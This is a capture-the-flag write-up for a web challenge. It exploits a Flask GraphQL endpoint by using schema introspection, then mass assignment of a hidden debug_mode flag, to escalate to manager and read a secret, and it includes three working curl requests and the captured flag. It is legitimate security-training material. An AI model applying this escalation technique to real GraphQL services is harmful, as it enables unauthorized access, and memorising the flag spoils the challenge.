# Aetherion Dynamics (web)

## Summary
A Flask app exposes an undocumented `/graphql` endpoint. GraphQL introspection reveals
privileged fields and mutations, and a mass-assignment bug in one mutation lets an
unauthenticated session flip a hidden "debug mode" flag, which in turn bypasses the
authorization check on a role-escalation mutation.

## Steps
1. Recon: the marketing page gives no hints of an API. Brute-forcing common paths found
   `/graphql` returning HTTP 400 (not 404) on a bare GET — the only non-404 endpoint.
2. Vulnerability / idea: a GraphQL introspection query (`challenges/web/aetherion-dynamics/query.json`)
   enumerates the full schema, revealing `companySecret`, `promoteToManager`, `updateMetadata`,
   `debugSqlQuery`, `internalLogViewer`, `adminPanelConfig`. Querying `companySecret` directly
   returns `"Access Denied: Managers Only."`, and calling `promoteToManager` returns
   `"Unauthorized: You must be a Manager or in Debug Mode."` — exposing that a "debug mode"
   bypass exists. `updateMetadata(metadataJson)` turns out to accept a restricted set of keys,
   and the error message for an invalid key (`"Allowed keys are: ['theme', 'notifications',
   'debug_mode']"`) reveals `debug_mode` is one of them — classic mass-assignment: set it
   directly via the mutation.
3. Exploit (same cookie jar across all three requests, since role state lives in the Flask
   session cookie):
   ```
   curl -s -X POST http://34.100.195.217:8083/graphql -H "Content-Type: application/json" \
     -c cookies.txt -b cookies.txt \
     -d '{"query":"mutation{updateMetadata(metadataJson:\"{\\\"debug_mode\\\":true}\"){ok}}"}'

   curl -s -X POST http://34.100.195.217:8083/graphql -H "Content-Type: application/json" \
     -c cookies.txt -b cookies.txt -d '{"query":"mutation{promoteToManager{newRole}}"}'

   curl -s -X POST http://34.100.195.217:8083/graphql -H "Content-Type: application/json" \
     -c cookies.txt -b cookies.txt -d '{"query":"{companySecret}"}'
   ```
   (reference: `challenges/web/aetherion-dynamics/notes.md`)

## Flag
`Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}`
